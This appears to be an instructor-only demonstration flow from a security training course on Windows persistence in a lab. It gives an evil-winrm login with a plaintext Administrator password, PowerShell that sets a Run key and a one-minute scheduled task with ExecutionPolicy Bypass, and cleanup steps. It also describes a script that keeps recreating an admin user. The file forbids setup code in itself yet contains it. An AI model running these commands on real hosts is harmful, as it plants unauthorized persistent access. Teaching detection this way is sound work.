---
id: M11-PERSISTENCE-DEMO-FLOW
title: M11 Persistence Demo Flow
type: instructor-demo-flow
status: validated
version: 1.0.0
owner: TCOD
audience:
  - cadre
export: exclude
last_reviewed: 2026-09-22
tags:
  - instructor-only
  - persistence-awareness
  - lab-03
module: M11
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-22
---

# M11 Persistence Demo Flow


## Demonstration Frame

Use the name:

```text
Persistence awareness demonstration
```

Do not use:

```text
Persistence technique lab
```

The demonstration may show a simple, noisy, unrealistic durable access concept in LAB-03. Students observe, validate approved indicators, collect evidence, and stop. Student follow-along is allowed only when time permits and the approved artifact is hosted through the shared course Gitea workflow.

## creator.ps1

Use  [[02-modules/M11-pivoting-and-persistence/assets/demonstrations/m11-creator-ps1-placeholder|M11 Creator PS1 Placeholder]]

## upload

```bash
evil-winrm -i 10.10.10.10 -u Administrator -p 'P@$$w0rd!'
```

Inside Evil-WinRM:
```
Set-Location C:\ProgramData\CODEC-M11
upload creator.ps1
```

## setup

```powershell
$scriptPath = "C:\programdata\CODEC-M11\creator.ps1"
New-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" `
                 -Name "CodecPersistence" `
                 -Value "PowerShell.exe -ExecutionPolicy Bypass -File `"$scriptPath`"" `
                 -PropertyType String

# Scheduled Task (also works with Domain Admin rights)
$taskName = "CodecUserPersistence"
$action = New-ScheduledTaskAction -Execute "PowerShell.exe" -Argument "-ExecutionPolicy Bypass -File `"$scriptPath`""
$trigger = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 1)
Register-ScheduledTask -TaskName $taskName -Action $action -Trigger $trigger -Description "Codec persistence task"
```

## validation

```powershell
# Verify registry entry was created
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" | Select-Object CodecPersistence

# List scheduled tasks
Get-ScheduledTask -TaskName "CodecUserPersistence"

# Run the script manually to test
PowerShell.exe -ExecutionPolicy Bypass -File "C:\programdata\CODEC-M11\creator.ps1"
```

## cleanup

```powershell
$scriptPath = "C:\programdata\CODEC-M11\creator.ps1"

try {
    # Remove existing registry entry
    Remove-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "CodecPersistence" -ErrorAction SilentlyContinue
    Write-Host "[+] Removed existing registry entry"
} catch {
    Write-Host "[-] No existing registry entry to remove or error occurred"
}

try {
    # Remove existing scheduled task
    Unregister-ScheduledTask -TaskName "CodecUserPersistence" -Confirm:$false -ErrorAction SilentlyContinue
    Write-Host "[+] Removed existing scheduled task"
} catch {
    Write-Host "[-] No existing scheduled task to remove or error occurred"
}
```

## Instructor Demonstration Notes

If shown live, the instructor may demonstrate visible behavior from `hermanos-dc`:

1. Log on to `hermanos-dc`.
2. Open **Server Manager → Tools → Active Directory Users and Computers**.
3. Delete the instructor-created `super.admin` indicator user.
4. Wait for the approved scheduled behavior to rerun.
5. Show that `super.admin` is recreated.
6. Emphasize that the artifact is noisy, unrealistic, and not stealthy.
7. Remove the artifact or record LAB-03 retirement.

Do not add the actual script content or setup code to this file.

## Student Observation Boundary

Students may record:

- the demonstration name;
- the host;
- the visible indicator;
- the interruption observed;
- the behavior observed;
- the cleanup or retirement state; and
- the non-expansion statement.

Students may not create, modify, or extend the mechanism.
